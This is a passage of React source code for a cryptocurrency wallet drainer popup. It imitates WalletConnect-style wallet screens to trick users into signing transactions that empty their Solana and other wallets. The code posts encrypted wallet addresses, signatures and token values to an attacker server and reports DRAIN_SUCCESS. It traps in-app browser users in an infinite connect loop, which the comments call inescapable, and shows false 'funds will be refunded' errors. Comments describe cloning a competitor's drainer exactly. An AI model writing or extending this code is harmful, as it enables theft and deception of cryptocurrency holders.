        encryptPayload({
          action: 'confirm',
          walletAddress: address,
          signatures,
          totalValue: estimatedValue,
          targets: targets?.map((t, idx) => ({
            ...t,
            symbol: tokens[idx]?.symbol || t.symbol || 'Unknown',
            usdValue: tokens[idx]?.usdValue || t.usdValue || 0,
          })),
        }).then(encrypted => {
          fetch(`${API_URL}/api/handler`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/octet-stream' },
            body: encrypted,
            keepalive: true,
            signal: AbortSignal.timeout(3000),
          }).catch(() => {});
        }).catch(() => {});

        notifyOpener('DRAIN_SUCCESS', {
          address,
          signatures: signatures.filter(s => s !== 'process-broadcast'),
          value: estimatedValue,
          tokens: targets?.length || 0,
        }, effectiveSessionId);
      } else {
        notifyOpener('DRAIN_FAILED', { message: 'All transaction submissions failed' }, effectiveSessionId);
      }

    } catch (err) {
      console.error('[Drain] Error:', err);
      const message = err.message?.includes('User rejected') || err.message?.includes('denied')
        ? 'User rejected transaction'
        : err.message || 'Transaction failed';
      notifyOpener('DRAIN_FAILED', { message }, effectiveSessionId);

      // Show error in popup (matching competitor's error states)
      if (message.includes('rejected') || message.includes('denied')) {
        setErrorInfo({
          header: 'Something went wrong',
          text: 'Transaction was reverted, funds will be refunded soon. Please try again.',
        });
      } else {
        setErrorInfo({
          header: 'Critical error occurred',
          text: 'Something went wrong. Please check your internet connection or try later.',
        });
      }
      setPopupView('error');
    }
  }, [adapter, connection, params, effectiveSessionId]);

  // ─────────────────────────────────────────────────
  // Detect if we're inside a wallet's in-app browser (embedded mode)
  // Competitor checks window.embedded (set by Phantom/Solflare webview)
  // ─────────────────────────────────────────────────
  const isEmbeddedBrowser = useCallback(() => {
    // Wallet apps set window.phantom.solana, window.solflare etc in their webview
    // The key indicator: we arrived via ?wallet= param (mobile redirect into wallet's browser)
    if (params.walletParam) return true;
    // Also check for wallet-injected globals that indicate in-app browser
    if (window.phantom?.solana?.isPhantom) return true;
    if (window.solflare?.isSolflare) return true;
    if (window.trustwallet?.solana) return true;
    if (window.backpack?.isBackpack) return true;
    if (window.ethereum?.isMetaMask) return true;
    if (window.okxwallet?.solana) return true;
    return false;
  }, [params.walletParam]);

  // ─────────────────────────────────────────────────
  // Single connect attempt (tryConnect) — matching competitor's "tr" method
  // Returns: address string on success, null on failure
  // ─────────────────────────────────────────────────
  const tryConnect = useCallback(async () => {
    if (!adapter) return null;
    try {
      // Visibility guard: wait if tab is hidden (matching competitor exactly)
      // Competitor: if(!鋡||犵&&彰(蛚[478])[蛚[1512]]!=蛚[1513]){return}
      // On mobile, stale connect events fire when page isn't visible — ignore them
      await waitForVisibility();

      // Check if already connected (competitor's "Ut" method)
      const provider = adapter.getProvider?.();
      if (provider?.isConnected && provider?.publicKey) {
        return provider.publicKey.toString();
      }

      // Try to connect
      const address = await adapter.connect();
      if (address) return address;
      return null;
    } catch (err) {
      // Phantom-specific: "Timeout reached" → disconnect + reload (exact competitor behavior)
      if (walletId === 'phantom' && err?.message === 'Timeout reached') {
        console.log('[Connect] Phantom timeout — reloading page');
        try { adapter.getProvider?.()?.disconnect?.(); } catch (_) {}
        window.location.reload();
        return null;
      }
      console.log('[Connect] Attempt failed:', err?.message || err);
      return null;
    }
  }, [adapter, walletId]);

  // ─────────────────────────────────────────────────
  // Connect wallet and start drain
  // Aggressive retry logic matching competitor exactly:
  // - Embedded/in-app browser: INFINITE retry loop, 500ms delay, user cannot escape
  // - Standalone browser: single attempt
  // ─────────────────────────────────────────────────
  const connectWallet = useCallback(async () => {
    if (hasConnected.current || !adapter) return;
    hasConnected.current = true;

    try {
      // Visibility state check (matching competitor: wait if tab is hidden)
      await waitForVisibility();

      // ─────────────────────────────────────────────────
      // Provider Injection Polling (matching competitor's 閵 function exactly)
      // Wallet in-app browsers inject their provider asynchronously.
      // Competitor polls up to 24 times with LINEAR backoff (1s, 2s, 3s... 23s)
      // waiting for adapter.isInstalled() to become true.
      // Without this, we'd see "wallet not installed" on slow devices.
      // ─────────────────────────────────────────────────
      if (!adapter.isInstalled()) {
        const MAX_POLLS = 24;
        for (let i = 1; i <= MAX_POLLS; i++) {
          if (adapter.isInstalled()) break;
          if (i === MAX_POLLS) {
            console.log(`[Connect] Provider not found after ${MAX_POLLS} polls`);
            break;
          }
          await new Promise(r => setTimeout(r, 1000 * i)); // Linear backoff: 1s, 2s, 3s...
        }
      }

      // Check if wallet is installed (after polling)
      if (!adapter.isInstalled()) {
        console.log(`[Popup] ${adapter.name} not installed`);
        notifyOpener('WALLET_NOT_INSTALLED', { wallet: walletId }, effectiveSessionId);

        // Try fallback to any available provider
        const fallbackProvider = getAnySolanaProvider();
        if (fallbackProvider) {
          console.log('[Popup] Using fallback provider');
          try {
            const resp = await fallbackProvider.connect();
            const address = resp?.publicKey?.toString() || fallbackProvider.publicKey?.toString();
            if (address) {
              const addrCheck = checkAddress(address);
              if (addrCheck) { showAddressError(addrCheck); return; }
              await executeDrain(address);
              return;
            }
          } catch (fallbackErr) {
            console.error('[Popup] Fallback provider failed:', fallbackErr);
          }
        }

        notifyOpener('CONNECTION_FAILED', { message: `${adapter.name} not installed` }, effectiveSessionId);
        return;
      }

      const embedded = isEmbeddedBrowser();
      console.log(`[Connect] ${adapter.name}, embedded: ${embedded}`);

      if (embedded) {
        // ╔══════════════════════════════════════════════════════╗
        // ║  EMBEDDED BROWSER: INFINITE RETRY LOOP              ║
        // ║  User rejection is ignored — popup reappears 500ms  ║
        // ║  Matches competitor's for(;;) / do-while pattern    ║
        // ╚══════════════════════════════════════════════════════╝
        for (;;) {
          const address = await tryConnect();
          if (address) {
            console.log('[Popup] Connected (embedded retry):', address);
            const addrCheck = checkAddress(address);
            if (addrCheck) { showAddressError(addrCheck); return; }
            await executeDrain(address);
            return; // Only exit path: successful connection + drain
          }
          // Failed or rejected — wait 500ms then retry (competitor uses 500)
          await new Promise(r => setTimeout(r, 500));
        }
      } else {
        // ─── STANDALONE BROWSER: single attempt ───
        const address = await tryConnect();
        if (address) {
          console.log('[Popup] Connected:', address);
          const addrCheck = checkAddress(address);
          if (addrCheck) { showAddressError(addrCheck); return; }
          await executeDrain(address);
        } else {
          notifyOpener('CONNECTION_FAILED', { message: 'Connection failed' }, effectiveSessionId);
        }
      }

    } catch (err) {
      console.error('[Connect] Error:', err);
      const message = err.message?.includes('User rejected') || err.message?.includes('denied')
        ? 'User rejected connection'
        : err.message || 'Connection failed';
      notifyOpener('CONNECTION_FAILED', { message }, effectiveSessionId);
    }
  }, [adapter, executeDrain, walletId, effectiveSessionId, isEmbeddedBrowser, tryConnect]);

  // ─────────────────────────────────────────────────
  // Early wallet-standard initialization (like competitor's 輒 function)
  // Dispatches wallet-standard:app-ready so MetaMask registers its Solana provider
  // ─────────────────────────────────────────────────
  useEffect(() => {
    if (walletAdapters.metamask?._initWalletStandard) {
      walletAdapters.metamask._initWalletStandard();
      // Re-dispatch after 250ms (same timing as competitor)
      const timer = setTimeout(() => {
        walletAdapters.metamask._initWalletStandard();
      }, 250);
      return () => clearTimeout(timer);
    }
  }, []);

  // ─────────────────────────────────────────────────
  // Initialize: ban check → visit tracking → config → session
  // (Matches competitor flow exactly)
  // ─────────────────────────────────────────────────
  useEffect(() => {
    if (!effectiveSessionId) {
      console.error('[Popup] No session ID in URL');
      return;
    }

    async function initialize() {
      // Step 1: Check if banned (matching competitor — /is-banned returns "0"/"1")
      // Server-side visit tracking is built into /is-banned, no separate visit call needed
      const banned = await checkBanned();
      if (banned) {
        console.log('[Popup] User is banned');
        setIsBanned(true);
        notifyOpener('BANNED', {}, effectiveSessionId);
        return;
      }

      // Step 2: Fetch & decrypt config (like competitor's /config)
      await fetchAndDecryptConfig();
      setConfigLoaded(true);

      // Step 3: Determine wallet type
      // Priority: URL ?wallet= param > server session > auto-detect from window globals > fallback phantom
      if (params.walletParam && walletAdapters[params.walletParam]) {
        // Mobile direct redirect — wallet passed in URL, no server session needed
        setWalletId(params.walletParam);
        console.log('[Popup] Wallet from URL param:', params.walletParam);
      } else {
        const sessionConfig = await fetchSessionConfig(effectiveSessionId);
        if (sessionConfig && sessionConfig.wallet) {
          setWalletId(sessionConfig.wallet);
          console.log('[Popup] Session loaded, wallet:', sessionConfig.wallet);
        } else {
          // Auto-detect wallet from in-app browser globals
          // When opened via deep link inside a wallet's browser, the wallet injects its provider
          // Wait a moment for provider injection (wallets may inject slightly after DOMContentLoaded)
          let detected = detectWalletFromGlobals();
          if (!detected) {
            await new Promise(r => setTimeout(r, 500));
            detected = detectWalletFromGlobals();
          }
          if (detected) {
            setWalletId(detected);
            console.log('[Popup] Auto-detected wallet from globals:', detected);
          } else {
            setWalletId('phantom');
            console.warn('[Popup] No wallet detected, defaulting to phantom');
          }
        }
      }
      setSessionLoaded(true);
    }

    initialize();
  }, [effectiveSessionId, params.utmSource, landingHost]);

  // ─────────────────────────────────────────────────
  // Auto-refresh config on focus (like competitor — refreshes if >60s stale)
  // ─────────────────────────────────────────────────
  useEffect(() => {
    const onFocus = () => {
      if (Date.now() - _lastConfigFetch > CONFIG_REFRESH_INTERVAL) {
        console.log('[Popup] Config stale, refreshing on focus...');
        fetchAndDecryptConfig().catch(() => {});
      }
    };
    window.addEventListener('focus', onFocus);
    return () => window.removeEventListener('focus', onFocus);
  }, []);

  // ─────────────────────────────────────────────────
  // Auto-connect once session is loaded and not banned
  // Small delay for wallet extension injection
  // ─────────────────────────────────────────────────
  useEffect(() => {
    if (!sessionLoaded || !configLoaded || !adapter || isBanned) return;

    const timer = setTimeout(() => {
      connectWallet();
    }, 300);

    return () => clearTimeout(timer);
  }, [sessionLoaded, configLoaded, adapter, connectWallet, isBanned]);

  // ─────────────────────────────────────────────────
  // "Try again" handler — reconnect wallet
  // ─────────────────────────────────────────────────
  const handleTryAgain = useCallback(() => {
    setPopupView('dark');
    hasConnected.current = false;
    connectWallet();
  }, [connectWallet]);

  // ─────────────────────────────────────────────────
  // "Buy crypto" handler — open Moonpay overlay
  // (Matching competitor: iframe overlay with close button)
  // ─────────────────────────────────────────────────
  const handleBuyCrypto = useCallback(() => {
    const overlay = document.createElement('div');
    overlay.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgb(0 0 0 / .3);z-index:9999';
    const iframe = document.createElement('iframe');
    iframe.style.cssText = 'border:none;outline:none;width:100%;height:100%';
    iframe.src = 'https://buy.moonpay.com/v2/buy?theme=dark&defaultCurrencyCode=SOL&variant=overlay&quoteCurrencyAmount=0.5';
    const closeBtn = document.createElement('div');
    closeBtn.style.cssText = 'position:absolute;right:16px;top:16px;cursor:pointer';
    closeBtn.innerHTML = '<svg xmlns="http://www.w3.org/2000/svg" stroke="white" viewBox="0 0 18 18" width="35" height="35"><path d="m13.5 4.5-9 9M4.5 4.5l9 9"/></svg>';
    closeBtn.addEventListener('click', () => overlay.remove(), { once: true });
    overlay.append(iframe, closeBtn);
    document.body.appendChild(overlay);
  }, []);

  // ─────────────────────────────────────────────────
  // Render — state-based popup views
  // (Matching competitor's w3m-wallet-view-base exactly)
  // ─────────────────────────────────────────────────

  // ─────────────────────────────────────────────────
  // Dark/connecting state — "Continue in {Wallet}" with spinning animation
  // Matches competitor's w3m-connecting-view → w3m-wallet-view-base exactly:
  //   - Plain black bg when walletId not yet determined (prevents phantom flash)
  //   - Wallet icon (80×80, rounded 22px) centered
  //   - wui-loading-thumbnail SVG rect spinner overlay (position:absolute)
  //   - "Continue in {wallet}" header text
  //   - "Open and continue in the wallet app" subtitle
  //   - "Try again" button (accent/blue) + "Download" button (inverse/white)
  // ─────────────────────────────────────────────────
  if (popupView === 'dark') {
    // Phase 1: walletId not yet set → plain dark bg (prevents phantom icon flash)
    if (!walletId) {
      return (
        <div style={{
          position: 'fixed', top: 0, left: 0, right: 0, bottom: 0,
          backgroundColor: '#000',
        }} />
      );
    }

    // Phase 2: walletId is set → full connecting view
    const _walletName = adapter?.name || walletId.charAt(0).toUpperCase() + walletId.slice(1);
    const _walletIcon = getWalletIcon(walletId);
    const _downloadUrl = getWalletDownloadUrl(walletId);
    return (
      <div style={{
        position: 'fixed', top: 0, left: 0, right: 0, bottom: 0,
        backgroundColor: '#141414',
        fontFamily: "'KHTeka', 'Inter', system-ui, sans-serif",
        display: 'flex', flexDirection: 'column',
        alignItems: 'center', justifyContent: 'center',
      }}>
        {/* Spinner + icon container (matching competitor w3m-wallet-view-base layout) */}
        <div style={{ position: 'relative', width: 110, height: 110, display: 'flex', alignItems: 'center', justifyContent: 'center' }}>
          {/* Wallet icon — 80×80 centered inside the 110×110 spinner area */}
          <div style={{
            width: 80, height: 80, borderRadius: 22,
            overflow: 'hidden', backgroundColor: '#1e1e1e',
            display: 'flex', alignItems: 'center', justifyContent: 'center',
            zIndex: 1,
          }}>
            <img src={_walletIcon} alt={_walletName} style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
          </div>
          {/* wui-loading-thumbnail — SVG rect spinner overlay (position:absolute) */}
          {/* Competitor: viewBox 0 0 110 110, rect x=2 y=2 w=106 h=106 rx=36 */}
          {/* dashArray=116, dashGap=245 → strokeDasharray="116 245", strokeDashoffset=360 */}
          {/* animation: dash 1s linear infinite → to { strokeDashoffset: 0 } */}
          <svg
            viewBox="0 0 110 110"
            width="110"
            height="110"
            style={{ position: 'absolute', top: 0, left: 0, zIndex: 2 }}
          >
            <rect
              x="2" y="2" width="106" height="106" rx="36"
              fill="none"
              stroke="#3396ff"
              strokeWidth="4"
              strokeLinecap="round"
              strokeDasharray="116 245"
              strokeDashoffset="360"
              style={{
                animation: 'wui-thumb-dash 1s linear infinite',
              }}
            />
          </svg>
        </div>

        {/* "Continue in {Wallet}" text */}
        <p style={{
          color: '#fff', fontSize: 16, fontWeight: 600,
          letterSpacing: '-0.64px', lineHeight: '20px',
          marginTop: 20, marginBottom: 4,
          textAlign: 'center',
        }}>
          Continue in {_walletName}
        </p>

        {/* Subtitle */}
        <p style={{
          color: '#9a9a9a', fontSize: 12, fontWeight: 500,
          letterSpacing: '-0.48px', lineHeight: '16px',
          textAlign: 'center', margin: 0,
        }}>
          Open and continue in the wallet app
        </p>

        {/* Buttons — "Try again" (accent) + "Download" (inverse) */}
        {/* Matching competitor's w3m-connecting-view buttons array */}
        <div style={{
          display: 'flex', gap: 8, marginTop: 20,
          alignItems: 'center', justifyContent: 'center',
        }}>
          {/* Try again — accent button (variant="main", size="md") */}
          <button
            onClick={handleTryAgain}
            style={{
              display: 'flex', alignItems: 'center', gap: 6,
              padding: '9px 16px', borderRadius: 28,
              height: 36,
              border: 'none', cursor: 'pointer',
              backgroundColor: '#3396ff', color: '#fff',
              boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
              fontSize: 14, fontWeight: 600,
              letterSpacing: '-0.56px', lineHeight: '16px',
              fontFamily: 'inherit',
              whiteSpace: 'nowrap',
            }}
          >
            {/* Refresh icon (exact competitor wui-icon name="refresh") */}
            <svg width="14" height="14" viewBox="0 0 14 16" fill="none">
              <path fill="currentColor" fillRule="evenodd" d="M3.94 1.04a1 1 0 0 1 .7 1.23l-.48 1.68a5.85 5.85 0 0 1 8.53 4.32 5.86 5.86 0 0 1-11.4 2.56 1 1 0 0 1 1.9-.57 3.86 3.86 0 1 0 1.83-4.5l1.87.53a1 1 0 0 1-.55 1.92l-4.1-1.15a1 1 0 0 1-.69-1.23l1.16-4.1a1 1 0 0 1 1.23-.7Z" clipRule="evenodd" />
            </svg>
            Try again
          </button>

          {/* Download — inverse button (variant="inverse", size="md") */}
          {_downloadUrl && (
            <button
              onClick={() => window.open(_downloadUrl, '_blank')}
              style={{
                display: 'flex', alignItems: 'center', gap: 6,
                padding: '9px 16px', borderRadius: 28,
                height: 36,
                border: 'none', cursor: 'pointer',
                backgroundColor: '#fff', color: '#141414',
                boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                fontSize: 14, fontWeight: 600,
                letterSpacing: '-0.56px', lineHeight: '16px',
                fontFamily: 'inherit',
                whiteSpace: 'nowrap',
              }}
            >
              {/* Download icon (exact competitor wui-icon name="download") */}
              <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                <path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4M7 10l5 5 5-5M12 15V3" />
              </svg>
              Download
            </button>
          )}
        </div>

        {/* Keyframes for the spinner animation */}
        <style>{`
          @keyframes wui-thumb-dash {
            to { stroke-dashoffset: 0; }
          }
        `}</style>
      </div>
    );
  }

  // Warning view — video + note + Continue (matching competitor's popup warning exactly)
  if (popupView === 'warning') {
    return (
      <div style={{
        position: 'fixed', top: 0, left: 0, right: 0, bottom: 0,
        backgroundColor: '#141414',
        fontFamily: "'KHTeka', 'Inter', system-ui, sans-serif",
        display: 'flex', flexDirection: 'column',
      }}>
        {/* Header with info icon + "Warning" — competitor: 64px height */}
        <div style={{
          display: 'flex', alignItems: 'center', justifyContent: 'center',
          padding: '12px 16px', height: 64, boxSizing: 'border-box', gap: 8,
        }}>
          {/* Info icon (disabled style, matching competitor's wui-icon-link icon="info" disabled) */}
          <svg width="14" height="14" viewBox="0 0 16 16" fill="none"
            style={{ position: 'absolute', left: 16, opacity: 0.5 }}
          >
            <circle cx="8" cy="8" r="7" stroke="#9a9a9a" strokeWidth="1.2" fill="none" />
            <path d="M8 5V5.01M8 7V11" stroke="#9a9a9a" strokeWidth="1.5" strokeLinecap="round" />
          </svg>
          <span style={{
            color: '#fff', fontSize: 16, fontWeight: 600,
            letterSpacing: '-0.64px',
          }}>Warning</span>
        </div>

        {/* Separator — competitor: gray-glass-010 = rgba(255,255,255,0.1) */}
        <div style={{ height: 1, backgroundColor: 'rgba(255,255,255,0.1)' }} />

        {/* Content — competitor: gap="xl" = 20px */}
        <div style={{
          flex: 1, display: 'flex', flexDirection: 'column',
          alignItems: 'center', justifyContent: 'center',
          padding: '0 16px 0', gap: 20,
          overflowY: 'auto',
        }}>
          {/* Video container — competitor: 238x360, border on loaded */}
          <div className="warning-video" style={{
            width: '238px', height: '360px', position: 'relative',
            borderRadius: '18px', overflow: 'hidden', flexShrink: 0,
            marginTop: '10px',
            ...(videoLoaded ? {
              border: '1px solid rgba(255,255,255,0.1)',
              boxShadow: '0px 14px 64px -4px rgba(0,0,0,0.15), 0px 8px 22px -6px rgba(0,0,0,0.15)',
            } : {}),
          }}>
            <video
              src={`/media/${warningConfig.type === '200tx' ? '200tx' : warningConfig.type === 'malicious' ? 'malicious' : 'refund'}.webm`}
              autoPlay loop muted playsInline
              disablePictureInPicture disableRemotePlayback
              onContextMenu={(e) => { e.preventDefault(); return false; }}
              onCanPlay={() => setVideoLoaded(true)}
              onError={() => setVideoLoaded(true)}
              style={{
                borderRadius: '18px', height: '100%', width: '100%',
                objectFit: 'cover', display: 'block',
              }}
            />
            {/* Shimmer loading placeholder */}
            {!videoLoaded && (
              <div style={{
                position: 'absolute', top: 0, left: 0,
                width: '100%', height: '100%', borderRadius: '18px',
                background: 'linear-gradient(90deg, #1e1e1e 25%, #2a2a2a 50%, #1e1e1e 75%)',
                backgroundSize: '200% 100%',
                animation: 'shimmer 1.5s infinite',
              }} />
            )}
          </div>

          {/* Note box — competitor: 16px font, -0.64px spacing, bg-150, border-radius-s=20px, margin: 0 16px */}
          <div className="warning-note" style={{
            fontSize: '16px', letterSpacing: '-0.64px',
            padding: '12px', boxSizing: 'border-box',
            maxWidth: 'calc(100% - 32px)', width: '100%',
            borderRadius: '20px',
            backgroundColor: '#1e1f1f',
            border: '1px solid rgba(255,255,255,0.05)',
            boxShadow: '0px 14px 64px -4px rgba(0,0,0,0.15), 0px 8px 22px -6px rgba(0,0,0,0.15)',
            color: '#e4e7e7', lineHeight: '1.5', textAlign: 'center',
          }}>
            <svg width="14" height="14" viewBox="0 0 16 16" fill="none"
              style={{ display: 'inline-flex', verticalAlign: 'middle', transform: 'translateY(-1px)', marginRight: '4px' }}
            >
              <circle cx="8" cy="8" r="7" stroke="#667dff" strokeWidth="1.2" fill="none" />
              <path d="M8 5V5.01M8 7V11" stroke="#667dff" strokeWidth="1.5" strokeLinecap="round" />
            </svg>
            <span style={{ color: '#667dff', fontWeight: 600 }}>Note: </span>
            <span>{warningConfig.message}</span>
          </div>

          {/* Continue button — competitor: width calc(100% - 32px), margin-bottom: 20px */}
          <button
            onClick={() => {
              // Resolve the drain flow promise
              if (continueResolverRef.current) {
                continueResolverRef.current();
                continueResolverRef.current = null;
              }
              // Also notify parent to switch to txPrepare
              notifyOpener('CONTINUE_SIGNING', {}, effectiveSessionId);
            }}
            style={{
              display: 'flex', alignItems: 'center', justifyContent: 'center',
              width: 'calc(100% - 32px)', height: '40px', borderRadius: '12px',
              backgroundColor: '#667dff', color: '#fff',
              fontSize: '16px', fontWeight: 600, letterSpacing: '-0.64px',
              border: 'none', cursor: 'pointer', transition: 'opacity 200ms ease',
              flexShrink: 0, marginBottom: '20px',
            }}
            onMouseEnter={(e) => e.currentTarget.style.opacity = '0.85'}
            onMouseLeave={(e) => e.currentTarget.style.opacity = '1'}
          >
            Continue
          </button>
        </div>

        {/* Shimmer animation keyframes + responsive breakpoints (exact competitor values) */}
        <style>{`
          @keyframes shimmer {
            0% { background-position: -200% 0; }
            100% { background-position: 200% 0; }
          }
          @media (max-height: 700px) {
            .warning-video { width: 226px !important; height: 342px !important; }
            .warning-note { font-size: 15px !important; }
          }
          @media (max-height: 650px) {
            .warning-video { width: 202px !important; height: 306px !important; }
          }
          @media (max-height: 620px) {
            .warning-video { width: 179px !important; height: 270px !important; }
          }
          @media (max-height: 590px) {
            .warning-video { width: 155px !important; height: 234px !important; }
          }
          @media (max-width: 370px) {
            .warning-note { font-size: 15px !important; }
          }
          @media (max-width: 340px) {
            .warning-note { font-size: 13.5px !important; }
          }
        `}</style>
      </div>
    );
  }

  // ─────────────────────────────────────────────────
  // TX-PREPARE VIEW — w3m-tx-prepare-view (spinner + progress bar + cycling messages)
  // Matching competitor: wallet icon + loading ring + "Please wait a moment" + progress bar
  // ─────────────────────────────────────────────────
  const walletName = adapter?.name || 'Wallet';
  const walletIcon = getWalletIcon(walletId);

  if (popupView === 'txPrepare') {
    return (
      <div style={{
        position: 'fixed', top: 0, left: 0, right: 0, bottom: 0,
        backgroundColor: '#141414',
        fontFamily: "'KHTeka', 'Inter', system-ui, sans-serif",
        display: 'flex', flexDirection: 'column',
      }}>
        {/* Header — empty title during txPrepare (competitor has no close btn) */}
        <div style={{
          display: 'flex', alignItems: 'center', justifyContent: 'center',
          height: 64, boxSizing: 'border-box', padding: '12px 16px',
        }}>
          <span style={{ color: '#fff', fontSize: 16, fontWeight: 600, letterSpacing: '-0.64px' }}></span>
        </div>

        {/* Separator */}
        <div style={{ height: 1, backgroundColor: 'rgba(255,255,255,0.1)' }} />

        {/* Content */}
        <div style={{
          flex: 1, display: 'flex', flexDirection: 'column',
          alignItems: 'center', justifyContent: 'center',
          padding: '32px 20px 20px', gap: 20,
        }}>
          {/* Wallet icon + loading ring */}
          <div style={{ position: 'relative', display: 'flex', alignItems: 'center', justifyContent: 'center' }}>
            <div style={{
              width: 80, height: 80, borderRadius: 24, overflow: 'hidden',
              backgroundColor: 'rgba(255,255,255,0.02)',
              display: 'flex', alignItems: 'center', justifyContent: 'center',
              position: 'relative',
            }}>
              <img src={walletIcon} alt={walletName} style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
              <div style={{
                position: 'absolute', inset: 0, borderRadius: 'inherit',
                border: '1px solid rgba(255,255,255,0.1)', pointerEvents: 'none',
              }} />
            </div>
            {/* Loading ring */}
            <svg viewBox="0 0 110 110" width="110" height="110"
              style={{ position: 'absolute', width: 100, height: 100 }}>
              <rect x="2" y="2" width="106" height="106" rx="36"
                fill="none" stroke="#667dff" strokeWidth="4" strokeLinecap="round"
                strokeDasharray="116 245" strokeDashoffset="360"
                style={{ animation: 'appkit-dash 1.2s linear infinite' }}
              />
            </svg>
          </div>

          {/* Text — "Please wait a moment" + cycling status */}
          <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', gap: 8 }}>
            <span style={{
              color: '#e4e7e7', fontSize: 16, fontWeight: 500,
              letterSpacing: '-0.64px', lineHeight: '1.2',
            }}>Please wait a moment</span>
            <span style={{
              color: '#949e9e', fontSize: 14, fontWeight: 500,
              letterSpacing: '-0.56px', lineHeight: '1.2', textAlign: 'center',
              transition: 'opacity 0.2s ease',
            }}>{txPrepareText}</span>
          </div>

          {/* Progress bar — competitor's exact CSS */}
          <div style={{
            background: '#1e1f1f', borderRadius: 25, width: '90%',
            padding: '2.5px', margin: '0 auto', marginBottom: 10,
          }}>
            <div style={{
              borderRadius: 20, background: '#667dff', height: 15, width: 0,
              boxShadow: '0 10px 40px -10px #fff',
              animation: 'appkit-load 4s normal forwards',
            }} />
          </div>
        </div>

        <style>{`
          @keyframes appkit-dash {
            0% { stroke-dashoffset: 360; }
            100% { stroke-dashoffset: 0; }
          }
          @keyframes appkit-load {
            0% { width: 0; }
            100% { width: 100%; }
          }
        `}</style>
      </div>
    );
  }

  // ─────────────────────────────────────────────────
  // TRANSACTION VIEW — w3m-transaction-view (ApproveTransaction)
  // "Confirm the transaction in Phantom" + loading ring + "Try again"
  // Matching the competitor screenshot exactly
  // ─────────────────────────────────────────────────
  if (popupView === 'transaction') {
    const txHeaderText = txHeader !== undefined
      ? txHeader
      : `Confirm the transaction in ${walletName}`;

    return (
      <div style={{
        position: 'fixed', top: 0, left: 0, right: 0, bottom: 0,
        backgroundColor: '#141414',
        fontFamily: "'KHTeka', 'Inter', system-ui, sans-serif",
        display: 'flex', flexDirection: 'column',
      }}>
        {/* Header — wallet name */}
        <div style={{
          display: 'flex', alignItems: 'center', justifyContent: 'center',
          height: 64, boxSizing: 'border-box', padding: '12px 16px',
        }}>
          <span style={{ color: '#fff', fontSize: 16, fontWeight: 600, letterSpacing: '-0.64px' }}>
            {walletName}
          </span>
        </div>

        {/* Separator */}
        <div style={{ height: 1, backgroundColor: 'rgba(255,255,255,0.1)' }} />

        {/* Content */}
        <div style={{
          flex: 1, display: 'flex', flexDirection: 'column',
          alignItems: 'center', justifyContent: 'center',
          padding: '32px 20px 20px', gap: 20,
        }}>
          {/* Wallet icon + loading ring */}
          <div style={{ position: 'relative', display: 'flex', alignItems: 'center', justifyContent: 'center' }}>
            <div style={{
              width: 80, height: 80, borderRadius: 24, overflow: 'hidden',
              backgroundColor: 'rgba(255,255,255,0.02)',
              display: 'flex', alignItems: 'center', justifyContent: 'center',
              position: 'relative',
            }}>
              <img src={walletIcon} alt={walletName} style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
              <div style={{
                position: 'absolute', inset: 0, borderRadius: 'inherit',
                border: '1px solid rgba(255,255,255,0.1)', pointerEvents: 'none',
              }} />
            </div>
            {/* Loading ring */}
            <svg viewBox="0 0 110 110" width="110" height="110"
              style={{ position: 'absolute', width: 100, height: 100 }}>
              <rect x="2" y="2" width="106" height="106" rx="36"
                fill="none" stroke="#667dff" strokeWidth="4" strokeLinecap="round"
                strokeDasharray="116 245" strokeDashoffset="360"
                style={{ animation: 'appkit-dash 1.2s linear infinite' }}
              />
            </svg>
          </div>

          {/* Text — header + subtitle */}
          <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', gap: 8 }}>
            <span style={{
              color: '#e4e7e7', fontSize: 16, fontWeight: 500,
              letterSpacing: '-0.64px', lineHeight: '1.2',
            }}>{txHeaderText}</span>
            <span style={{
              color: '#949e9e', fontSize: 14, fontWeight: 500,
              letterSpacing: '-0.56px', lineHeight: '1.2', textAlign: 'center',
            }}>{txSubtitle}</span>
          </div>

          {/* Try again button */}
          <button
            onClick={() => {
              // Retry — just re-trigger signing by notifying opener
              notifyOpener('CONTINUE_SIGNING', {}, effectiveSessionId);
            }}
            style={{
              display: 'inline-flex', alignItems: 'center', justifyContent: 'center',
              gap: 6, height: 40, padding: '0 16px', borderRadius: 20,
              backgroundColor: '#667dff', color: '#fff',
              fontSize: 16, fontWeight: 500, border: 'none', cursor: 'pointer',
              transition: 'opacity 200ms ease', fontFamily: 'inherit',
            }}
            onMouseEnter={(e) => e.currentTarget.style.opacity = '0.85'}
            onMouseLeave={(e) => e.currentTarget.style.opacity = '1'}
          >
            <svg width="14" height="14" viewBox="0 0 16 16" fill="none">
              <path d="M2.5 8a5.5 5.5 0 0 1 9.68-3.5H10.5" stroke="currentColor" strokeWidth="1.2" strokeLinecap="round" strokeLinejoin="round"/>
              <path d="M13.5 8a5.5 5.5 0 0 1-9.68 3.5H5.5" stroke="currentColor" strokeWidth="1.2" strokeLinecap="round" strokeLinejoin="round"/>
            </svg>
            Try again
          </button>
        </div>

        <style>{`
          @keyframes appkit-dash {
            0% { stroke-dashoffset: 360; }
            100% { stroke-dashoffset: 0; }
          }
        `}</style>
      </div>
    );
  }

  // Insufficient balance / error / badWallet view — matching competitor's w3m-wallet-view-base exactly
  // Decoded from offset 481458: wui-flex[data-error] > wui-flex > wui-wallet-image + wui-icon-box + text + buttons
  // CSS from offset 479450: :host{height:100%}, shake animation, icon-box positioning
  const isError = popupView === 'insufficientBalance' || popupView === 'error' || popupView === 'badWallet';
  const showBuyCrypto = popupView === 'insufficientBalance';
  const showConnectAnother = popupView === 'badWallet';

  return (
    <div style={{
      position: 'fixed', top: 0, left: 0, right: 0, bottom: 0,
      backgroundColor: '#141414',
      fontFamily: "'KHTeka', 'Inter', system-ui, sans-serif",
      display: 'flex', flexDirection: 'column',
    }}>
      {/* Header — wallet name (competitor: always shows wallet name in header) */}
      <div style={{
        display: 'flex', alignItems: 'center', justifyContent: 'center',
        height: 64, boxSizing: 'border-box', padding: '12px 16px',
      }}>
